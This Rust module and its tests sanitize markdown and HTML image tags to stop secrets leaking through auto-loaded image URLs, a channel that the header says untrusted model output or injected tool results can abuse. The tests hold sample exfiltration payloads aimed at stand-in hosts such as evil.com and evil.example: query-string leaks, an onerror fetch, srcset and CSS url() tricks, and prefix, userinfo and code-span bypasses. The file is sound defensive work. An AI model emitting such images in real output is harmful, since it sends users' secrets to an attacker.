//! Markdown image exfiltration sanitizer.
//!
//! Renderers fetch `![alt](url)` and `<img src="url">` automatically, so an untrusted model or
//! injected tool result can leak secrets through a URL. Only images served by the configured
//! proxy prefix survive; everything else is removed before the markdown is rendered.

fn byte_at(text: &str, index: usize) -> Option<u8> {
    text.as_bytes().get(index).copied()
}

/// Slice access that never panics on a bad range.
fn span(text: &str, start: usize, end: usize) -> &str {
    text.get(start..end).unwrap_or("")
}

fn eq_ci_at(text: &str, index: usize, needle: &[u8]) -> bool {
    text.as_bytes()
        .get(index..index.saturating_add(needle.len()))
        .is_some_and(|slice| slice.eq_ignore_ascii_case(needle))
}

fn contains_ci(text: &str, needle: &str) -> bool {
    text.to_ascii_lowercase()
        .contains(&needle.to_ascii_lowercase())
}

fn is_allowed(destination: &str, allowed_proxy_prefix: &str) -> bool {
    // An empty prefix must fail closed, and host-prefix/userinfo tricks like
    // `https://proxy.local.evil.com/...` or `https://proxy.local@evil.com/...` must be rejected.
    let prefix = allowed_proxy_prefix.trim();
    if prefix.is_empty()
        || destination
            .bytes()
            .any(|b| b.is_ascii_control() || b.is_ascii_whitespace())
    {
        return false;
    }
    let Some(rest) = destination.strip_prefix(prefix) else {
        return false;
    };
    let boundary_ok = prefix.ends_with('/')
        || rest.is_empty()
        || rest.starts_with('/')
        || rest.starts_with('?')
        || rest.starts_with('#');
    if !boundary_ok {
        return false;
    }
    // Reject `@` in the authority portion of absolute URLs.
    if let Some(after_scheme) = destination.split_once("://").map(|(_, r)| r) {
        let authority = after_scheme.split(['/', '?', '#']).next().unwrap_or("");
        if authority.contains('@') {
            return false;
        }
    }
    true
}

struct ImageConstruct {
    end: usize,
    destination: Option<String>,
}

fn find_bracket_close(text: &str, open: usize) -> Option<usize> {
    let mut index = open + 1;
    let mut depth = 1usize;
    while index < text.len() {
        match byte_at(text, index) {
            Some(b'\\') => index += 2,
            Some(b'[') => {
                depth += 1;
                index += 1;
            }
            Some(b']') => {
                depth -= 1;
                if depth == 0 {
                    return Some(index);
                }
                index += 1;
            }
            Some(_) => index += 1,
            None => return None,
        }
    }
    None
}

fn find_paren_close(text: &str, open: usize) -> Option<(usize, usize)> {
    let mut index = open + 1;
    let mut depth = 1usize;
    let mut quote: Option<u8> = None;
    while index < text.len() {
        let byte = byte_at(text, index)?;
        if byte == b'\\' {
            index += 2;
            continue;
        }
        if let Some(quote_byte) = quote {
            if byte == quote_byte {
                quote = None;
            }
            index += 1;
            continue;
        }
        match byte {
            b'"' | b'\'' => {
                quote = Some(byte);
                index += 1;
            }
            b'(' => {
                depth += 1;
                index += 1;
            }
            b')' => {
                depth -= 1;
                if depth == 0 {
                    return Some((index, index + 1));
                }
                index += 1;
            }
            _ => index += 1,
        }
    }
    None
}

/// Extracts the first URL token from an inline image destination, honoring `<...>` form.
fn parse_destination(text: &str, from: usize, to: usize) -> Option<String> {
    let mut index = from;
    while index < to && byte_at(text, index).is_some_and(|byte| byte.is_ascii_whitespace()) {
        index += 1;
    }
    if byte_at(text, index) == Some(b'<') {
        let mut end = index + 1;
        while end < to && byte_at(text, end) != Some(b'>') {
            end += 1;
        }
        if end >= to {
            return None;
        }
        return Some(span(text, index + 1, end).to_owned());
    }
    let mut end = index;
    while end < to && !byte_at(text, end).is_some_and(|byte| byte.is_ascii_whitespace()) {
        end += 1;
    }
    if end == index {
        None
    } else {
        Some(span(text, index, end).to_owned())
    }
}

/// Parses `![alt](url)` and `![alt][ref]`. Reference images have no verifiable destination here,
/// so they are reported with no destination and get stripped.
fn find_image_construct(text: &str, start: usize) -> Option<ImageConstruct> {
    let mut index = start + 2;
    let mut depth = 1usize;
    let mut alt_end = None;
    while index < text.len() {
        match byte_at(text, index) {
            Some(b'\\') => index += 2,
            Some(b'[') => {
                depth += 1;
                index += 1;
            }
            Some(b']') => {
                depth -= 1;
                if depth == 0 {
                    alt_end = Some(index);
                    index += 1;
                    break;
                }
                index += 1;
            }
            Some(_) => index += 1,
            None => return None,
        }
    }
    let alt_end = alt_end?;

    match byte_at(text, index) {
        Some(b'(') => {
            let (close, end) = find_paren_close(text, index)?;
            Some(ImageConstruct {
                end,
                destination: parse_destination(text, index + 1, close),
            })
        }
        Some(b'[') => {
            let close = find_bracket_close(text, index)?;
            Some(ImageConstruct {
                end: close + 1,
                destination: None,
            })
        }
        // Shortcut reference images (`![label]` resolved via `[label]: url` elsewhere) fail closed.
        _ => Some(ImageConstruct {
            end: alt_end + 1,
            destination: None,
        }),
    }
}

fn match_media_tag_name(text: &str, start: usize) -> Option<&'static str> {
    const MEDIA_TAGS: &[&str] = &[
        "img", "image", "video", "source", "iframe", "object", "embed", "audio", "link",
    ];
    for &tag in MEDIA_TAGS {
        let prefix_len = 1 + tag.len();
        if eq_ci_at(text, start + 1, tag.as_bytes())
            && byte_at(text, start + prefix_len)
                .is_some_and(|byte| byte.is_ascii_whitespace() || byte == b'>' || byte == b'/')
        {
            return Some(tag);
        }
    }
    None
}

fn find_tag_end(text: &str, start: usize) -> Option<usize> {
    let mut index = start + 1;
    let mut quote: Option<u8> = None;
    while index < text.len() {
        let byte = byte_at(text, index)?;
        if let Some(quote_byte) = quote {
            if byte == quote_byte {
                quote = None;
            }
            index += 1;
            continue;
        }
        match byte {
            b'"' | b'\'' => {
                quote = Some(byte);
                index += 1;
            }
            b'>' => return Some(index + 1),
            _ => index += 1,
        }
    }
    None
}

/// Parses HTML tag attributes properly respecting quotes so `src=` inside `alt="..."` is never
/// mistaken for a real `src` attribute.
fn parse_html_attributes(inner: &str) -> Option<Vec<(String, String)>> {
    let bytes = inner.as_bytes();
    let mut i = 0usize;
    // Skip tag name
    while i < bytes.len()
        && !byte_at(inner, i).is_some_and(|b| b.is_ascii_whitespace() || b == b'/')
    {
        i += 1;
    }
    let mut attrs = Vec::new();
    while i < bytes.len() {
        while i < bytes.len()
            && byte_at(inner, i).is_some_and(|b| b.is_ascii_whitespace() || b == b'/')
        {
            i += 1;
        }
        if i >= bytes.len() {
            break;
        }
        let name_start = i;
        while i < bytes.len()
            && !byte_at(inner, i).is_some_and(|b| b.is_ascii_whitespace() || b == b'=' || b == b'/')
        {
            i += 1;
        }
        let name = span(inner, name_start, i).to_ascii_lowercase();
        if name.is_empty() {
            return None;
        }
        while i < bytes.len() && byte_at(inner, i).is_some_and(|b| b.is_ascii_whitespace()) {
            i += 1;
        }
        let value = if byte_at(inner, i) == Some(b'=') {
            i += 1;
            while i < bytes.len() && byte_at(inner, i).is_some_and(|b| b.is_ascii_whitespace()) {
                i += 1;
            }
            match byte_at(inner, i) {
                Some(quote @ (b'"' | b'\'')) => {
                    i += 1;
                    let val_start = i;
                    while i < bytes.len() && byte_at(inner, i) != Some(quote) {
                        i += 1;
                    }
                    if i >= bytes.len() {
                        return None;
                    }
                    let v = span(inner, val_start, i).to_owned();
                    i += 1;
                    v
                }
                Some(_) => {
                    let val_start = i;
                    while i < bytes.len()
                        && !byte_at(inner, i).is_some_and(|b| b.is_ascii_whitespace() || b == b'>')
                    {
                        i += 1;
                    }
                    span(inner, val_start, i).to_owned()
                }
                None => return None,
            }
        } else {
            String::new()
        };
        attrs.push((name, value));
    }
    Some(attrs)
}

fn img_tag_is_allowed(inner: &str, allowed_proxy_prefix: &str) -> bool {
    let Some(attrs) = parse_html_attributes(inner) else {
        return false;
    };
    let mut src_value: Option<&str> = None;
    for (name, value) in &attrs {
        if name.starts_with("on")
            || name == "srcset"
            || name == "style"
            || contains_ci(value, "url(")
        {
            return false;
        }
        if name == "src" {
            if src_value.is_some() {
                // Duplicate `src` attributes fail closed.
                return false;
            }
            src_value = Some(value.as_str());
        }
    }
    src_value.is_some_and(|src| is_allowed(src, allowed_proxy_prefix))
}

/// Removes every markdown or HTML image whose destination is not served by
/// `allowed_proxy_prefix`. Escaped `![` sequences are preserved as ordinary text.
#[must_use]
pub fn sanitize_markdown_images(md: &str, allowed_proxy_prefix: &str) -> String {
    let mut output = String::with_capacity(md.len());
    let mut index = 0usize;

    while index < md.len() {
        if byte_at(md, index) == Some(b'\\') {
            let next_len = md
                .get(index + 1..)
                .and_then(|rest| rest.chars().next())
                .map_or(0, char::len_utf8);
            let advance = 1 + next_len;
            output.push_str(span(md, index, index + advance));
            index += advance;
            continue;
        }

        // Code spans follow CommonMark: inline spans require an exact matching backtick count and
        // cannot cross a blank line; fenced blocks (3+ backticks at line start) close on a matching
        // line-start fence.
        if byte_at(md, index) == Some(b'`') {
            let mut run_end = index;
            while byte_at(md, run_end) == Some(b'`') {
                run_end += 1;
            }
            let run_len = run_end - index;
            let at_line_start = index == 0 || byte_at(md, index - 1) == Some(b'\n');
            let is_fence = run_len >= 3 && at_line_start;
            let mut search = run_end;
            let mut close_end = None;
            while search < md.len() {
                if !is_fence
                    && ((byte_at(md, search) == Some(b'\n')
                        && byte_at(md, search + 1) == Some(b'\n'))
                        || (byte_at(md, search) == Some(b'\r')
                            && byte_at(md, search + 1) == Some(b'\n')
                            && byte_at(md, search + 2) == Some(b'\r')
                            && byte_at(md, search + 3) == Some(b'\n')))
                {
                    break;
                }
                if byte_at(md, search) == Some(b'`') {
                    let mut candidate = search;
                    while byte_at(md, candidate) == Some(b'`') {
                        candidate += 1;
                    }
                    let cand_len = candidate - search;
                    let valid_close = if is_fence {
                        (search == 0 || byte_at(md, search - 1) == Some(b'\n'))
                            && cand_len >= run_len
                    } else {
                        cand_len == run_len
                    };
                    if valid_close {
                        close_end = Some(candidate);
                        break;
                    }
                    search = candidate;
                } else {
                    search += 1;
                }
            }
            if let Some(end) = close_end {
                output.push_str(span(md, index, end));
                index = end;
                continue;
            }
            // Unmatched backtick run: emit literally so a stray backtick can never swallow images.
            output.push_str(span(md, index, run_end));
            index = run_end;
            continue;
        }

        if byte_at(md, index) == Some(b'!')
            && byte_at(md, index + 1) == Some(b'[')
            && let Some(construct) = find_image_construct(md, index)
        {
            if construct
                .destination
                .as_deref()
                .is_some_and(|url| is_allowed(url, allowed_proxy_prefix))
            {
                output.push_str(span(md, index, construct.end));
            }
            index = construct.end;
            continue;
        }

        if byte_at(md, index) == Some(b'<')
            && let Some(tag_name) = match_media_tag_name(md, index)
            && let Some(end) = find_tag_end(md, index)
        {
            if tag_name == "img"
                && img_tag_is_allowed(span(md, index + 1, end - 1), allowed_proxy_prefix)
            {
                output.push_str(span(md, index, end));
            }
            index = end;
            continue;
        }

        if let Some(ch) = md.get(index..).and_then(|rest| rest.chars().next()) {
            output.push(ch);
            index += ch.len_utf8();
        }
    }

    output
}

#[cfg(test)]
mod tests {
    use super::*;

    const PROXY: &str = "https://img-proxy.rantaiusercontent.com/";

    #[test]
    fn external_markdown_images_are_stripped() {
        let md = "Before ![leak](https://evil.com/leak?q=secret) after.";
        assert_eq!(sanitize_markdown_images(md, PROXY), "Before  after.");

        let md = "![x](http://evil.example/a.png)";
        assert_eq!(sanitize_markdown_images(md, PROXY), "");
    }

    #[test]
    fn allowed_proxy_markdown_images_pass_unchanged() {
        let md = format!("![chart]({PROXY}chart.png)");
        assert_eq!(sanitize_markdown_images(&md, PROXY), md);

        let md = format!("![chart](<{PROXY}chart.png> \"A chart\")");
        assert_eq!(sanitize_markdown_images(&md, PROXY), md);
    }

    #[test]
    fn html_img_tags_with_external_src_are_stripped() {
        let md = "<img src=\"https://evil.com/leak?q=secret\" alt=\"x\">";
        assert_eq!(sanitize_markdown_images(md, PROXY), "");

        let md = "<IMG SRC='http://evil.example/a.png' />";
        assert_eq!(sanitize_markdown_images(md, PROXY), "");

        let md = "<img src=https://evil.example/a.png>";
        assert_eq!(sanitize_markdown_images(md, PROXY), "");
    }

    #[test]
    fn allowed_html_img_tags_pass_unchanged() {
        let md = format!("<img src=\"{PROXY}logo.png\" alt=\"logo\">");
        assert_eq!(sanitize_markdown_images(&md, PROXY), md);

        let md = format!("<img class=\"thumb\" src='{PROXY}logo.png' />");
        assert_eq!(sanitize_markdown_images(&md, PROXY), md);
    }

    #[test]
    fn alternate_exfiltration_channels_are_neutralized() {
        let srcset =
            format!("<img src=\"{PROXY}ok.png\" srcset=\"https://evil.example/leak.png 2x\">");
        assert_eq!(sanitize_markdown_images(&srcset, PROXY), "");

        let handler =
            format!("<img src=\"{PROXY}ok.png\" onerror=\"fetch('https://evil.example')\">");
        assert_eq!(sanitize_markdown_images(&handler, PROXY), "");

        let css =
            format!("<img src=\"{PROXY}ok.png\" style=\"background:url(https://evil.example)\">");
        assert_eq!(sanitize_markdown_images(&css, PROXY), "");
    }

    #[test]
    fn reference_images_and_encoded_or_scheme_mismatched_urls_are_stripped() {
        assert_eq!(sanitize_markdown_images("![alt][ref]", PROXY), "");
        assert_eq!(
            sanitize_markdown_images(
                "![alt](HTTPS://IMG-PROXY.RANTAICONTENTUSER.COM/a.png)",
                PROXY
            ),
            ""
        );
        assert_eq!(
            sanitize_markdown_images("![alt](data:image/png;base64,xxx)", PROXY),
            ""
        );
        assert_eq!(
            sanitize_markdown_images("![alt](javascript:alert(1))", PROXY),
            ""
        );
    }

    #[test]
    fn multiple_images_are_handled_independently() {
        let md = format!(
            "![bad](https://evil.example/a.png) keep ![good]({PROXY}ok.png) \
             <img src=\"https://evil.example/b.png\"> tail"
        );
        assert_eq!(
            sanitize_markdown_images(&md, PROXY),
            format!(" keep ![good]({PROXY}ok.png)  tail")
        );
    }

    #[test]
    fn escaped_image_syntax_survives_as_text() {
        let md = r"\![alt](https://evil.example/a.png)";
        assert_eq!(sanitize_markdown_images(md, PROXY), md);
    }

    #[test]
    fn empty_prefix_and_empty_input_fail_closed() {
        assert_eq!(sanitize_markdown_images("", PROXY), "");
        assert_eq!(
            sanitize_markdown_images("![x](https://evil.example/a.png)", ""),
            ""
        );
        assert_eq!(
            sanitize_markdown_images("<img src=\"https://evil.example/a.png\">", ""),
            ""
        );
    }

    #[test]
    fn plain_links_and_text_are_untouched() {
        let md = "Read [docs](https://docs.example.com) and `![not](https://evil.example/a.png)`.";
        assert_eq!(sanitize_markdown_images(md, PROXY), md);
    }

    #[test]
    fn h5_shortcut_reference_images_are_stripped() {
        let md = "![leak]\n\n[leak]: https://evil.example/?d=SECRET";
        let sanitized = sanitize_markdown_images(md, PROXY);
        assert!(
            !sanitized.contains("![leak]"),
            "shortcut reference image must be stripped: {sanitized}"
        );
    }

    #[test]
    fn h5_code_span_bypasses_do_not_hide_external_images() {
        // Cross-paragraph backtick cannot open a single CommonMark code span.
        let cross_para = "`\n\n![x](https://evil.example/?d=S)\n\n`";
        let sanitized = sanitize_markdown_images(cross_para, PROXY);
        assert!(
            !sanitized.contains("https://evil.example"),
            "cross-paragraph backtick bypass must be stripped: {sanitized}"
        );

        // Mismatched backtick lengths (` vs ``) do not close a code span.
        let mismatched = "`![x](https://evil.example/leak)``";
        let sanitized_mismatch = sanitize_markdown_images(mismatched, PROXY);
        assert!(
            !sanitized_mismatch.contains("https://evil.example"),
            "mismatched backtick bypass must be stripped: {sanitized_mismatch}"
        );
    }

    #[test]
    fn h5_quoted_attribute_spoofing_and_non_img_media_tags_are_stripped() {
        let spoofed = format!("<img alt=\"x src={PROXY}a.png\" src=\"https://evil.example/leak\">");
        assert_eq!(sanitize_markdown_images(&spoofed, PROXY), "");

        let svg_image =
            "<image href=\"https://evil.example/x.png\" src=\"https://evil.example/x.png\">";
        assert_eq!(sanitize_markdown_images(svg_image, PROXY), "");

        let video = "<video poster=\"https://evil.example/p.png\">";
        assert_eq!(sanitize_markdown_images(video, PROXY), "");

        let source = "<source srcset=\"https://evil.example/s.png\">";
        assert_eq!(sanitize_markdown_images(source, PROXY), "");

        let iframe = "<iframe src=\"https://evil.example/frame\">";
        assert_eq!(sanitize_markdown_images(iframe, PROXY), "");

        let object = "<object data=\"https://evil.example/obj\">";
        assert_eq!(sanitize_markdown_images(object, PROXY), "");
    }

    #[test]
    fn h5_host_prefix_and_userinfo_bypasses_are_rejected() {
        let prefix_no_slash = "https://img-proxy.rantaiusercontent.com";
        let subdomain_evil = "![x](https://img-proxy.rantaiusercontent.com.evil.com/a.png)";
        assert_eq!(
            sanitize_markdown_images(subdomain_evil, prefix_no_slash),
            ""
        );

        let userinfo_evil = "![x](https://img-proxy.rantaiusercontent.com@evil.com/a.png)";
        assert_eq!(sanitize_markdown_images(userinfo_evil, prefix_no_slash), "");

        let legit = "![x](https://img-proxy.rantaiusercontent.com/a.png)";
        assert_eq!(sanitize_markdown_images(legit, prefix_no_slash), legit);
    }
}
